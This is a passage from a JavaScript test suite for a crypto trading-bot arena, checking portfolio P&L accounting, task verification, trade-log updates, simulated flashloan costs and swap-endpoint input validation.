    { agentId: "b1", symbol: "WBTC/USDC", timestamp: T3, details: { fromToken: "WBTC", toToken: "USDC", fromAmount: "2.0", toAmount: "140000", fromUsd: 140000, toUsd: 140000, gasUsd: 5 } },
  ];

  it("parses decimal strings into exact base units", () => {
    // 1e-18 would round to 0 in a float, silently zeroing a lot's cost basis.
    expect(toBaseUnits("0.000000000000000001", 18).toString()).toBe("1");
    expect(toBaseUnits("1.5", 8).toString()).toBe("150000000");
    expect(toBaseUnits("2.0", 18).toString()).toBe("2000000000000000000");
    expect(fromBaseUnits(150000000n, 8)).toBe("1.5");
    expect(fromBaseUnits(1n, 18)).toBe("0.000000000000000001");
  });

  it("uses each token's real decimals", () => {
    expect(toBaseUnits("1", 6).toString()).toBe("1000000");              // USDC
    expect(toBaseUnits("1", 18).toString()).toBe("1000000000000000000"); // WETH
  });

  it("realises the correct P&L on a round trip", () => {
    const L = buildLedger(roundTrip, { method: "FIFO" });
    expect(L.summary().realizedPnlUsd).toBe(39985);
    expect(L.summary().openPositions).toBe(0);
  });

  it("REGRESSION: total P&L is identical under every cost basis method", () => {
    // The method changes WHEN a gain is recognised, never how much was made.
    // If these ever diverge, a method is double-counting or dropping value.
    const seen = COST_BASIS_METHODS.map((m) => buildLedger(roundTrip, { method: m }).summary().realizedPnlUsd);
    expect(new Set(seen).size).toBe(1);
    expect(seen[0]).toBe(39985);
  });

  it("gas is charged exactly once, never double counted", () => {
    // 3 trades x $5 = $15. Charging it on both the lot and the disposal would
    // make the result $15 short again.
    const L = buildLedger(roundTrip, { method: "FIFO" });
    expect(L.summary().gasUsd).toBe(15);
    expect(L.summary().realizedPnlUsd).toBe(40000 - 15);
  });

  it("treats the cash leg as a transfer, not a disposal", () => {
    // USDC is the arena's working balance. Spending it to open a position is
    // not a realised gain, and must not warn about a missing cost basis.
    const L = buildLedger(roundTrip, { method: "FIFO" });
    expect(L.summary().warnings.length).toBe(0);
  });

  it("orders trades by time regardless of input order", () => {
    // The trade log is stored newest-first for display. Feeding that straight in
    // would make FIFO consume lots in the wrong order.
    const shuffled = [roundTrip[2], roundTrip[0], roundTrip[1]];
    expect(buildLedger(shuffled, { method: "FIFO" }).summary().realizedPnlUsd).toBe(39985);
  });

  it("splits closed lots into short and long term for CGT", () => {
    const L = buildLedger(roundTrip, { method: "FIFO" });
    // Both lots were acquired within 12 months of the September exit.
    const split = L.taxLotSplit(new Date("2026-09-05T00:00:00.000Z"));
    expect(split.shortTermLots).toBe(2);
    expect(split.longTermLots).toBe(0);
    expect(split.shortTermGainUsd).toBe(39990); // gross, before gas
  });

  it("marks open positions to market for unrealised P&L", () => {
    const L = new PortfolioLedger({ method: "FIFO" });
    L.applyTrade({ fromToken: "USDC", toToken: "WBTC", fromAmount: "60000", toAmount: "1.0", fromUsd: 60000, toUsd: 60000, botId: "b1", timestamp: T1 });
    const open = L.unrealized(() => 55000);
    expect(open.length).toBe(1);
    expect(open[0].token).toBe("WBTC");
    expect(open[0].costBasisUsd).toBe(60000);
    expect(open[0].valueUsd).toBe(55000);
    expect(open[0].unrealizedUsd).toBe(-5000);
  });

  it("warns rather than inventing a basis for an unrecorded disposal", () => {
    const L = new PortfolioLedger({ method: "FIFO" });
    L.applyTrade({ fromToken: "WBTC", toToken: "USDC", fromAmount: "1.0", toAmount: "60000", fromUsd: 60000, toUsd: 60000, botId: "b1", timestamp: T1 });
    expect(L.summary().warnings.length > 0).toBe(true);
  });
  it("keeps each bot's positions separate", () => {
    const L = new PortfolioLedger({ method: "FIFO" });
    L.applyTrade({ fromToken: "USDC", toToken: "WBTC", fromAmount: "1000", toAmount: "0.1", fromUsd: 1000, toUsd: 1000, botId: "botA", timestamp: T1 });
    L.applyTrade({ fromToken: "USDC", toToken: "WBTC", fromAmount: "2000", toAmount: "0.2", fromUsd: 2000, toUsd: 2000, botId: "botB", timestamp: T1 });
    L.applyTrade({ fromToken: "WBTC", toToken: "USDC", fromAmount: "0.1", toAmount: "1200", fromUsd: 1200, toUsd: 1200, botId: "botA", timestamp: T3 });
    const s = L.summary();
    // botA realised +200; botB still holds its untouched position.
    expect(s.realizedByBot.botA).toBe(200);
    expect(s.realizedByBot.botB).toBe(0);
    expect(s.openPositions).toBe(1);
  });

  it("detects drift when the chain disagrees with the ledger", () => {
    const L = new PortfolioLedger({ method: "FIFO" });
    L.applyTrade({ fromToken: "USDC", toToken: "WBTC", fromAmount: "60000", toAmount: "1.0", fromUsd: 60000, toUsd: 60000, botId: "b1", timestamp: T1 });

    const matching = L.reconcile({ WBTC: "1.0", USDC: "0" }, { priceOf: () => 60000 });
    expect(matching.ok).toBe(true);

    // A stranded balance the ledger never recorded.
    const drifted = L.reconcile({ WBTC: "1.5", USDC: "0" }, { priceOf: () => 60000 });
    expect(drifted.ok).toBe(false);
    expect(drifted.positions.find((p) => p.token === "WBTC").diffFormatted).toBe("+0.5");
  });

  it("round-trips USD through fixed point without drift", () => {
    expect(Math.abs(fixedToUsd(usdToFixed(0.1)) - 0.1) < 1e-9).toBe(true);
    expect(usdToFixed(1.30).toString()).toBe("1300000");
    expect(usdToFixed(null)).toBe(0n);
    expect(usdToFixed(NaN)).toBe(0n);
  });
});

describe("Task / Earn Module", () => {
  const registry = require("./services/task-registry.js");
  const { ethers } = require("ethers");

  it("declares how every task is verified", () => {
    // A task with no declared verification would be a claim the UI cannot
    // honestly present, so every one must carry a known value.
    const allowed = ["PROVEN", "ATTESTED", "EXTERNAL_UNAVAILABLE"];
    for (const t of registry.TASKS) {
      expect(allowed.includes(t.verification)).toBe(true);
      expect(typeof t.rewardUsd).toBe("number");
    }
  });

  it("refuses a task that needs an unconfigured third-party API", () => {
    const v = registry.verifyTask("join_discord", { tradeLogs: [] });
    expect(v.ok).toBe(false);
    expect(v.reason).toMatch(/not configured/i);
  });

  it("verifies first_trade from the real trade log", () => {
    expect(registry.verifyTask("first_trade", { tradeLogs: [] }).ok).toBe(false);
    const withTrade = [{ details: { txHash: "0x" + "ab".repeat(32) } }];
    const v = registry.verifyTask("first_trade", { tradeLogs: withTrade });
    expect(v.ok).toBe(true);
    expect(v.evidence.tradeCount).toBe(1);
  });

  it("verifies trade volume against stored USD legs", () => {
    const low = [{ amount: 10, details: { fromUsd: 10 } }];
    expect(registry.verifyTask("trade_volume", { tradeLogs: low }).ok).toBe(false);
    const high = [{ amount: 60, details: { fromUsd: 60 } }, { amount: 50, details: { fromUsd: 50 } }];
    expect(registry.verifyTask("trade_volume", { tradeLogs: high }).ok).toBe(true);
  });

  it("verifies realised profit only from a positive booked P&L", () => {
    expect(registry.verifyTask("realised_profit", { pnlByTxHash: { "0xaa": -5 } }).ok).toBe(false);
    expect(registry.verifyTask("realised_profit", { pnlByTxHash: { "0xaa": 12.5 } }).ok).toBe(true);
  });

  it("marks an attested task as NOT proven", () => {
    // Self-reported is not verified. Collapsing the two would let an
    // unverified claim be displayed as a win.
    const v = registry.verifyTask("share_win", {});
    expect(v.ok).toBe(true);
    expect(v.evidence.verified).toBe(false);
  });

  it("reports payout configuration honestly", () => {
    const cfg = registry.payoutConfiguration();
    expect(typeof cfg.enabled).toBe("boolean");
    if (!cfg.enabled) {
      expect(cfg.missing.length).toBeGreaterThan(0);
      expect(cfg.detail).toMatch(/NOT configured/i);
    }
  });

  it("records a claim as PENDING when no payout path exists", () => {
    const db = require("./data/database");
    const addr = "0x" + "55".repeat(20);
    const cfg = registry.payoutConfiguration();
    const rec = db.recordTaskClaim(addr, "wallet_connected", {
      payoutStatus: cfg.enabled ? "ELIGIBLE" : "PENDING_CONFIGURATION",
      verification: "ATTESTED", proven: false, rewardUsd: 1, reason: "test"
    });
    expect(rec.taskId).toBe("wallet_connected");
    expect(rec.address).toBe(addr.toLowerCase());
    // createdAt must survive a second write, or a record's age resets.
    const again = db.recordTaskClaim(addr, "wallet_connected", { reason: "second" });
    expect(again.createdAt).toBe(rec.createdAt);
    delete db.data.taskClaims[addr.toLowerCase() + ":wallet_connected"];
    db.save();
  });
});

describe("database save does not block the event loop", () => {
  it("debounces save() and persists on flushSync()", () => {
    const fs = require("fs");
    const db = require("./data/database");
    // save() must schedule, not write synchronously: a burst of trade
    // mutations used to serialise+write the whole DB file per call and
    // hang the app under load.
    db.save();
    expect(db._dirty).toBe(true);
    expect(!!db._saveTimer).toBe(true);
    db.flushSync();
    expect(db._dirty).toBe(false);
    expect(!!db._saveTimer).toBe(false);
    const onDisk = JSON.parse(fs.readFileSync(db.dbFile, "utf8"));
    expect(typeof onDisk.users).toBe("object");
    expect(Array.isArray(onDisk.tradeLogs)).toBe(true);
  });
});

describe("login clears the local emergency-stop flag", () => {
  it("setupApp resets globalKilled (logout sets it; re-entry must clear it)", () => {
    const fs = require("fs");
    const html = fs.readFileSync("index.html", "utf8");
    const setupStart = html.indexOf("function setupApp(");
    expect(setupStart > 0).toBe(true);
    const setupHead = html.slice(setupStart, setupStart + 2500);
    expect(setupHead.includes("globalKilled = false")).toBe(true);
    // A genuine server halt must be re-applied after the local reset.
    expect(setupHead.includes("syncKillSwitchButton")).toBe(true);
  });
});

describe("positions cannot hang past exit time", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");
  it("getLivePrice does not early-return null for unmapped symbols", () => {
    const start = html.indexOf("async function getLivePrice");
    expect(start > 0).toBe(true);
    const head = html.slice(start, start + 400);
    expect(head.includes("toUpperCase()]; if(!id)")).toBe(false);
    expect(html.includes("allowStale")).toBe(true);
  });
  it("exit sweeper force-closes overdue positions, flat-exit capped", () => {
    expect(html.includes("function exitSweeper()")).toBe(true);
    expect(html.includes("_flatExit")).toBe(true);
  });
});


describe("spin HOLD failure fixes (14 Dec 2026 live demo)", () => {
  const fs = require("fs");
  const vm = require("vm");
  const html = fs.readFileSync("index.html", "utf8");
  function loadHelpers() {
    const a = html.indexOf("const STABLECOIN_SYMBOLS");
    const b = html.indexOf("// ── Rule-based fallback", a);
    const c = html.indexOf("function generateFallbackAgentVote");
    const d = html.indexOf("const EXIT_TIMES", c);
    expect(a > 0 && b > a && c > b && d > c).toBe(true);
    const sandbox = { console, marketCache: [], currentGas: 0, gasHardCeiling: 999 };
    vm.createContext(sandbox);
    vm.runInContext(html.slice(a, b) + "\n" + html.slice(c, d) +
      "\n;({STABLECOIN_SYMBOLS,isStablecoinSymbol,selectTargetCoin,orphanedOpenLogs,generateFallbackAgentVote})", sandbox);
    return vm.runInContext("({isStablecoinSymbol,selectTargetCoin,orphanedOpenLogs,generateFallbackAgentVote})", sandbox);
  }
  const market = [
    { symbol: "usdc", price_change_percentage_24h: 0.01, total_volume: 2e10 },
    { symbol: "usdt", price_change_percentage_24h: -0.02, total_volume: 3e10 },
    { symbol: "eth", price_change_percentage_24h: 2.1, total_volume: 2e10 },
    { symbol: "btc", price_change_percentage_24h: 0.9, total_volume: 3e10 },
    { symbol: "sol", price_change_percentage_24h: -4.0, total_volume: 5e9 },
  ];
  it("never selects a stablecoin, CONSERVATIVE included", () => {
    const A = loadHelpers();
    for (const p of ["AGGRESSIVE","CONSERVATIVE","MOMENTUM","CONTRARIAN","BALANCED"]) {
      const coin = A.selectTargetCoin(market, p);
      expect(A.isStablecoinSymbol(coin.symbol)).toBe(false);
    }
    expect(A.selectTargetCoin(market, "CONSERVATIVE").symbol).toBe("btc");
    expect(A.selectTargetCoin([{symbol:"usdc",price_change_percentage_24h:0,total_volume:1e10}], "BALANCED")).toBe(null);
  });
  it("fallback votes on the target token move, not top-5 average", () => {
    const A = loadHelpers();
    const summary = "SOL: $100 | 24h: -4.0% | Vol: $5M\nETH: $3000 | 24h: 2.1% | Vol: $9M";
    expect(A.generateFallbackAgentVote("momentum", summary, "ETH").vote).toBe("LONG");
    expect(A.generateFallbackAgentVote("momentum", summary, "SOL").vote).toBe("SHORT");
    expect(A.generateFallbackAgentVote("momentum", "USDC: $1 | 24h: 0.0%", "USDC").vote).toBe("HOLD");
  });
  it("HOLD is a clean logged no-trade, spin errors carry a message", () => {
    expect(html).toContain("HOLD — no trade, capital saved");
    expect(html).toContain("isHold:true, status:'hold'");
    expect(html).toContain("Spin failed: '+_msg");
    expect(html).toContain("generateFallbackAgentVote(agentType, marketSummary");
  });
  it("CONSERVATIVE picks a tradeable mover, unanimous directional passes", () => {
    const A = loadHelpers();
    const flat = [
      { symbol: "ada", price_change_percentage_24h: 0.2, total_volume: 5e9 },
      { symbol: "btc", price_change_percentage_24h: 0.9, total_volume: 3e10 },
      { symbol: "eth", price_change_percentage_24h: 2.1, total_volume: 2e10 },
    ];
    expect(A.selectTargetCoin(flat, "CONSERVATIVE").symbol).toBe("btc");
    expect(html).toContain("unanimousDirectional");
    expect(html).toContain("opposingVotes===0");
  });
  it("reconcile clears stale paper OPEN, skips live and on-chain", () => {
    const db = require("./data/database.js");
    const fake = { data: { tradeLogs: [
      { id: "a", positionId: "1", address: "demo@x", status: "OPEN", details: {} },
      { id: "b", positionId: "2", address: "demo@x", status: "OPEN", details: {} },
      { id: "c", positionId: "3", address: "demo@x", status: "OPEN", details: { onchain: true } },
      { id: "d", positionId: "4", address: "other@x", status: "OPEN", details: {} },
      { id: "e", positionId: "5", address: "demo@x", status: "CLOSED", details: {} },
    ] }, save() {} };
    const r = db.reconcileOrphanedOpenLogs.call(fake, "demo@x", ["2"]);
    expect(r.cleared).toBe(1);
    expect(r.skippedOnchain).toBe(1);
    expect(fake.data.tradeLogs[0].status).toBe("ORPHANED");
    expect(fake.data.tradeLogs[1].status).toBe("OPEN");
    expect(fake.data.tradeLogs[2].status).toBe("OPEN");
    expect(html).toContain("CLEAR STALE OPEN");
    expect(fs.readFileSync("server.js", "utf8")).toContain("/api/user/tradelogs/reconcile-orphans");
  });
  it("orphaned OPEN rows are not live positions", () => {
    const A = loadHelpers();
    const logs = [
      { positionId: "1", status: "OPEN" },
      { positionId: "2", status: "OPEN" },
      { positionId: "3", status: "CLOSED" },
      { positionId: "4", details: { status: "OPEN" } },
    ];
    const orphans = A.orphanedOpenLogs(logs, ["2"]);
    expect(orphans.map(t => t.positionId).join(",")).toBe("1,4");
    expect(html).toContain("'ORPHANED'");
  });
});

describe("variable hold times + FLASHLOAN ARB instant method", () => {
  const fs = require("fs");
  const vm = require("vm");
  const html = fs.readFileSync("index.html", "utf8");

  // Load the real tables/helpers/cost model out of index.html so the
  // tests exercise the shipped code, not a copy of it.
  function loadArena() {
    const tStart = html.indexOf("const EXIT_TIMES");
    const tEnd = html.indexOf("const COINGECKO_IDS", tStart);
    const cStart = html.indexOf("function computeCosts");
    const cEnd = html.indexOf("// SHADOW BASELINES", cStart);
    expect(tStart > 0 && tEnd > tStart).toBe(true);
    expect(cStart > 0 && cEnd > cStart).toBe(true);
    const sandbox = { console, liveFundingRates: {}, marketCache: [] };
    vm.createContext(sandbox);
    vm.runInContext(
      html.slice(tStart, tEnd) + "\n" + html.slice(cStart, cEnd) +
      "\n;({ EXIT_TIMES, GAS_COSTS_BASE, SPREAD_BPS, HOLD_MINUTES, holdMsFor," +
      " FLASHLOAN_NOTIONAL_MULT, FLASHLOAN_FEE_BPS, FLASHLOAN_CHANCE," +
      " maybeFlashloanArb, simulateFlashloanSpreadBps, computeCosts, volatilityFilter });",
      sandbox
    );
    const out = vm.runInContext(
      "({ EXIT_TIMES, GAS_COSTS_BASE, SPREAD_BPS, HOLD_MINUTES, holdMsFor," +
      " FLASHLOAN_NOTIONAL_MULT, FLASHLOAN_FEE_BPS, FLASHLOAN_CHANCE," +
      " maybeFlashloanArb, simulateFlashloanSpreadBps, computeCosts, volatilityFilter })",
      sandbox
    );
    out._sandbox = sandbox;
    return out;
  }

  it("holds aggressive bots shorter than conservative for the same method", () => {
    const A = loadArena();
    for (const method of ["SPOT LONG", "SPOT SHORT", "PERP LONG", "PERP SHORT", "YIELD FARM"]) {
      expect(A.holdMsFor(method, "AGGRESSIVE")).toBeLessThan(A.holdMsFor(method, "CONSERVATIVE"));
      expect(A.holdMsFor(method, "AGGRESSIVE")).toBeLessThan(A.holdMsFor(method, "BALANCED"));
      expect(A.holdMsFor(method, "BALANCED")).toBeLessThan(A.holdMsFor(method, "CONSERVATIVE"));
    }
    // BALANCED keeps the EXIT_TIMES bases (rescaled 13 Dec 2026: 30m–8h); whole minutes everywhere.
    expect(A.holdMsFor("SPOT LONG", "BALANCED")).toBe(60 * 60000);
    expect(A.holdMsFor("PERP LONG", "BALANCED")).toBe(90 * 60000);
    expect(A.holdMsFor("YIELD FARM", "BALANCED")).toBe(240 * 60000);
    expect(A.holdMsFor("SPOT LONG", "AGGRESSIVE")).toBe(30 * 60000);
    expect(A.holdMsFor("SPOT LONG", "CONSERVATIVE")).toBe(120 * 60000);
    for (const p of Object.keys(A.HOLD_MINUTES)) {
      for (const m of ["SPOT LONG", "PERP SHORT", "YIELD FARM"]) {
        expect(A.holdMsFor(m, p) % 60000).toBe(0);
      }
    }
    // Unknown personality falls back to BALANCED; HOLD/flashloan never hold.
    expect(A.holdMsFor("SPOT LONG", "NOPE")).toBe(60 * 60000);
    expect(A.holdMsFor("HOLD", "AGGRESSIVE")).toBe(0);
    expect(A.holdMsFor("FLASHLOAN ARB", "AGGRESSIVE")).toBe(0);
  });

  it("volatility filter blocks stablecoin bleed, passes real movers, exempts flashloan", () => {
    const A = loadArena();
    const bot = { personality: "BALANCED" };
    // Stablecoin: 0.01% 24h → sigma floored 0.25%, 1h expected move
    // 0.8*0.25*sqrt(1/24)=0.041% < 2x spot costs (~0.11%) → blocked.
    A._sandbox.marketCache = [{ symbol: "usds", price_change_percentage_24h: 0.01 }];
    const stable = A.volatilityFilter({ token: "USDS", method: "SPOT LONG" }, bot, 1, 1e9);
    expect(stable.pass).toBe(false);
    expect(stable.expectedMovePct).toBeLessThan(stable.requiredPct);
    // Real mover: 3% 24h → expected 0.49% over 1h → passes.
    A._sandbox.marketCache = [{ symbol: "trx", price_change_percentage_24h: 3 }];
    expect(A.volatilityFilter({ token: "TRX", method: "SPOT LONG" }, bot, 1, 1e9).pass).toBe(true);
    // Quiet coin, long hold: 0.4% 24h, CONSERVATIVE YIELD 8h →
    // 0.8*0.4*sqrt(8/24)=0.185% > required → floor not frozen.
    A._sandbox.marketCache = [{ symbol: "ada", price_change_percentage_24h: 0.4 }];
    expect(A.volatilityFilter({ token: "ADA", method: "YIELD FARM" }, { personality: "CONSERVATIVE" }, 1, 1e9).pass).toBe(true);
    // Flashloan + HOLD exempt; unknown token never blocks.
    A._sandbox.marketCache = [{ symbol: "usds", price_change_percentage_24h: 0.01 }];
    expect(A.volatilityFilter({ token: "USDS", method: "FLASHLOAN ARB" }, bot, 1, 1e9).pass).toBe(true);
    expect(A.volatilityFilter({ token: "USDS", method: "HOLD" }, bot, 1, 1e9).pass).toBe(true);
    expect(A.volatilityFilter({ token: "NOPE", method: "SPOT LONG" }, bot, 1, 1e9).pass).toBe(true);
    // Wired into the spin path with ticker reasoning.
    expect(html).toContain("Vol too low to clear costs");
  });

  it("lands the personality hold on the position at open", () => {
    // openPosition computes exitDuration from method+personality and
    // stamps it (and exitTime) on the position; the countdown, time-exit
    // timer, TIME +Xm reason, baselines and CSV all read pos.exitDuration.
    expect(html).toContain("const exitDuration = holdMsFor(decision.method, bot.personality);");
    expect(html).toContain("exitTime: Date.now()+exitDuration,");
    expect(html).toContain("pos._earlyExitReason = 'TIME +' + Math.round((pos.exitDuration||0)/60000) + 'm';");
  });

  it("covers FLASHLOAN ARB in every method table", () => {
    const A = loadArena();
    expect(A.EXIT_TIMES["FLASHLOAN ARB"]).toBe(0);
    expect(A.GAS_COSTS_BASE["FLASHLOAN ARB"]).toBeGreaterThan(0);
    expect(A.SPREAD_BPS["FLASHLOAN ARB"]).toBeGreaterThan(0);
    expect(html).toContain("'FLASHLOAN ARB':'⚡'");
    expect(html).toContain("'FLASHLOAN ARB':6");
    expect(html).toContain("{e:'⚡',l:'FLASH'}");
  });

  it("only substitutes flashloan occasionally, never in Crucible or for HOLD", () => {
    const A = loadArena();
    const always = () => 0;      // rng below every chance
    const never = () => 0.999;   // rng above every chance
    expect(A.maybeFlashloanArb("SPOT LONG", "AGGRESSIVE", false, always)).toBe("FLASHLOAN ARB");
    expect(A.maybeFlashloanArb("SPOT LONG", "AGGRESSIVE", false, never)).toBe("SPOT LONG");
    expect(A.maybeFlashloanArb("SPOT LONG", "AGGRESSIVE", true, always)).toBe("SPOT LONG");
    expect(A.maybeFlashloanArb("HOLD", "AGGRESSIVE", false, always)).toBe("HOLD");
    for (const p of Object.keys(A.FLASHLOAN_CHANCE)) {
      expect(A.FLASHLOAN_CHANCE[p]).toBeGreaterThan(0);
      expect(A.FLASHLOAN_CHANCE[p]).toBeLessThanOrEqual(0.15);
    }
    // Wired into all three method-selection paths.
    expect(html.split("maybeFlashloanArb(method, bot?.personality, crucibleMode)").length - 1).toBe(3);
  });

  it("closes flashloan instantly with no timer or open position left behind", () => {
    const start = html.indexOf("async function openPosition");
    const end = html.indexOf("function startLivePnlTicker", start);
    const fn = html.slice(start, end);
    const flashAt = fn.indexOf("if (decision.method === 'FLASHLOAN ARB')");
    const timerAt = fn.indexOf("pos.exitTimer = setTimeout");
    expect(flashAt > 0).toBe(true);
    // Instant settle runs (and returns) before any exit timer is armed.
    expect(flashAt < timerAt).toBe(true);
    expect(fn).toContain("pos._earlyExitReason = 'FLASHLOAN INSTANT';");
    expect(fn).toContain("await checkExit(pos, bot);");
    // checkExit settles at the simulated spread price, not a live quote,
    // and removes the position from openPositions on the normal path.
    expect(html).toContain("pos.flashloan.exitPrice");
    expect(html).toContain("openPositions=openPositions.filter(p=>p.id!==pos.id);");
    // Paper only: never routed on-chain.
    expect(html).toContain("decision.method !== 'FLASHLOAN ARB'");
  });

  it("charges honest flashloan costs: zero spread loses, EV is negative", () => {
    const A = loadArena();
    const costs = A.computeCosts("FLASHLOAN ARB", 1, 1e9, 1.0, "ETH", 0);
    // Fee 5bps + spread 2bps on $50 notional, plus fixed gas.
    expect(costs.notional).toBe(50);
    expect(costs.flashloanFee).toBeCloseTo(0.025, 6);
    expect(costs.gas).toBe(A.GAS_COSTS_BASE["FLASHLOAN ARB"]);
    expect(costs.total).toBeGreaterThan(0.03);
    // Zero captured spread => raw P&L 0 => net is the full cost, a loss.
    const netZeroSpread = 0 - costs.total;
    expect(netZeroSpread).toBeLessThan(0);
    // Seeded simulation: mean net P&L per $1 attempt is negative and
    // wins are occasional, not routine (scanner evidence: no edge).
    let seed = 123456789;
    const rng = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
    let wins = 0, totalNet = 0;
    const N = 4000;
    for (let i = 0; i < N; i++) {
      const spreadBps = A.simulateFlashloanSpreadBps(rng);
      const gross = costs.notional * spreadBps / 10000;
      const net = gross - costs.total;
      if (net > 0) wins++;
      totalNet += net;
    }
    expect(totalNet / N).toBeLessThan(0);
    expect(wins / N).toBeGreaterThan(0.02);
    expect(wins / N).toBeLessThan(0.5);
  });
});

describe("On-chain Evidence Links", () => {
  it("builds a BaseScan URL for a real transaction hash", () => {
    const engine = require("./services/OnchainExecutionEngine");
    const hash = "0x" + "ab".repeat(32);
    const url = engine.getTxExplorerUrl(hash);
    expect(url).toContain("basescan.org/tx/" + hash);
  });

  it("returns null rather than a broken link without a valid hash", () => {
    const engine = require("./services/OnchainExecutionEngine");
    // A dry run has no hash. Returning a link to "undefined" would look like
    // evidence exists when none does.
    expect(engine.getTxExplorerUrl(null)).toBe(null);
    expect(engine.getTxExplorerUrl("")).toBe(null);
    expect(engine.getTxExplorerUrl("0xdeadbeef")).toBe(null);
    expect(engine.getTxExplorerUrl("not-a-hash")).toBe(null);
  });

  it("builds an address URL only for a valid address", () => {
    const engine = require("./services/OnchainExecutionEngine");
    expect(engine.getAddressExplorerUrl("0x" + "11".repeat(20))).toContain("basescan.org/address/");
    expect(engine.getAddressExplorerUrl("nope")).toBe(null);
  });
});

describe("Trade Log Open/Close Lifecycle", () => {
  const db = require("./data/database");
  const A = "0x" + "9a".repeat(20);
  const key = (pid) => A + ":pos_" + pid;

  const cleanup = () => {
    for (const k of Object.keys(db.data.tradeLogs)) {
      if (db.data.tradeLogs[k] && db.data.tradeLogs[k].address === A) {
        db.data.tradeLogs.splice(k, 1);
      }
    }
    db.save();
  };

  it("writes one row on open", () => {
    cleanup();
    db.upsertTradeLog({
      address: A, positionId: "pos_1", agentId: "b1", symbol: "ETH/USD",
      amount: 0.5, pnl: 0, details: { status: "OPEN", openedAt: "2026-05-01T00:00:00.000Z" }
    });
    expect(db.getTradeLogs(A).length).toBe(1);
    cleanup();
  });

  it("REGRESSION: a close UPDATES the open row instead of appending", () => {
    // Appending would double the trade count and traded volume, corrupting
    // both the P&L ledger and the task checks that count trades.
    cleanup();
    db.upsertTradeLog({ address: A, positionId: "pos_2", symbol: "ETH/USD", amount: 0.5, pnl: 0, details: { status: "OPEN", openedAt: "2026-05-01T00:00:00.000Z" } });
    db.upsertTradeLog({ address: A, positionId: "pos_2", symbol: "ETH/USD", amount: 0.5, pnl: 0.12, details: { status: "CLOSED", entryPrice: 2500 } });
    const logs = db.getTradeLogs(A);
    expect(logs.length).toBe(1);
    expect(logs[0].status).toBe("CLOSED");
    expect(logs[0].pnl).toBe(0.12);
    cleanup();
  });

  it("REGRESSION: openedAt survives the close update", () => {
    // openedAt drives the short/long-term CGT split. Resetting it on close
    // would make every trade look brand new at the moment it finished.
    cleanup();
    const opened = "2026-01-01T00:00:00.000Z";
    db.upsertTradeLog({ address: A, positionId: "pos_3", symbol: "ETH/USD", details: { status: "OPEN", openedAt: opened } });
    db.upsertTradeLog({ address: A, positionId: "pos_3", symbol: "ETH/USD", pnl: 1, details: { status: "CLOSED", openedAt: "2026-09-01T00:00:00.000Z" } });
    expect(db.getTradeLogs(A)[0].openedAt).toBe(opened);
    cleanup();
  });

  it("merges details rather than blanking the entry on close", () => {
    cleanup();
    db.upsertTradeLog({ address: A, positionId: "pos_4", symbol: "ETH/USD", details: { status: "OPEN", entryPrice: 2500, regime: "BULL" } });
    db.upsertTradeLog({ address: A, positionId: "pos_4", symbol: "ETH/USD", pnl: 2, details: { status: "CLOSED", exitPrice: 2600 } });
    const rec = db.getTradeLogs(A)[0];
    expect(rec.details.entryPrice).toBe(2500);
    expect(rec.details.exitPrice).toBe(2600);
    expect(rec.details.regime).toBe("BULL");
    cleanup();
  });

  it("keeps different positions as separate rows", () => {
    cleanup();
    db.upsertTradeLog({ address: A, positionId: "pos_a", symbol: "ETH/USD", details: { status: "OPEN" } });
    db.upsertTradeLog({ address: A, positionId: "pos_b", symbol: "SOL/USD", details: { status: "OPEN" } });
    expect(db.getTradeLogs(A).length).toBe(2);
    cleanup();
  });

  it("excludes paper trades from the on-chain ledger", () => {
    // The browser writes paper positions to the same log and stamps them
    // onchain:false. Counting them as real fills would report positions the
    // wallet never held. Each record is a full round trip so it would open a
    // lot if it were included.
    const { buildLedger } = require("./services/portfolio-accounting.js");
    const onchain = {
      address: A, agentId: "b1", symbol: "USDC/WBTC", timestamp: "2026-01-01T00:00:00.000Z",
      details: { fromToken: "USDC", toToken: "WBTC", fromAmount: "1000", toAmount: "0.02", fromUsd: 1000, toUsd: 1000, txHash: "0x" + "ab".repeat(32), onchain: true }
    };
    const paper = {
      address: A, agentId: "b1", symbol: "USDC/SOL", timestamp: "2026-01-02T00:00:00.000Z",
      details: { fromToken: "USDC", toToken: "SOL", fromAmount: "500", toAmount: "1.0", fromUsd: 500, toUsd: 500, onchain: false }
    };
    // Only the on-chain trade opens a position.
    expect(buildLedger([onchain, paper]).summary().openPositions).toBe(1);
    // Paper included opens both.
    expect(buildLedger([onchain, paper], { includePaper: true }).summary().openPositions).toBe(2);
  });

  it("keeps legacy records that carry no onchain flag", () => {
    // Absence of the flag is not proof of simulation. Dropping these would
    // silently zero the P&L of every trade logged before the flag existed.
    const { buildLedger } = require("./services/portfolio-accounting.js");
    const legacy = {
      address: A, agentId: "b1", symbol: "USDC/WBTC", timestamp: "2026-01-01T00:00:00.000Z",
      details: { fromToken: "USDC", toToken: "WBTC", fromAmount: "1000", toAmount: "0.02", fromUsd: 1000, toUsd: 1000 }
    };
    expect(buildLedger([legacy]).summary().openPositions).toBe(1);
  });
});

describe("Swap Execution Endpoint Security", () => {


  const server = require("./server.js");

  it("rejects swap requests with missing or invalid parameters", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/execute/swap"
    );
    expect(Boolean(route)).toBe(true);

    // Each invalid payload, with the specific error the route must return.
    // The route distinguishes a MISSING size from other invalid parameters,
    // because `amount` (a token quantity) and `amountUSD` (a dollar budget)
    // are separate fields and sending neither is its own mistake.
    const invalidPayloads = [
      [{}, "Missing size: provide \"amount\" (token quantity) or \"amountUSD\" (dollar budget)."],
      [{ fromToken: "WETH" }, "Missing size: provide \"amount\" (token quantity) or \"amountUSD\" (dollar budget)."],
      [{ fromToken: "WETH", toToken: "USDC" }, "Missing size: provide \"amount\" (token quantity) or \"amountUSD\" (dollar budget)."],
      [{ fromToken: "WETH", toToken: "USDC", amount: -5 }, "amount must be a positive number"],
      [{ fromToken: "WETH", toToken: "USDC", amount: "invalid" }, "amount must be a positive number"],
      [{ fromToken: "WETH", toToken: "USDC", amount: 10, slippage: -0.1 }, "Invalid swap parameters"],
      [{ fromToken: "WETH", toToken: "USDC", amount: 10, slippage: 1.5 }, "Invalid swap parameters"],
      // Ambiguous sizing must be refused rather than guessed.
      [{ fromToken: "WETH", toToken: "USDC", amount: 1, amountUSD: 1 }, "Supply either \"amount\" (a token quantity) or \"amountUSD\" (a dollar budget), not both."],
      [{ fromToken: "WETH", toToken: "USDC", amountUSD: -1 }, "amountUSD must be a positive number"],
    ];

    for (const [body, expectedError] of invalidPayloads) {
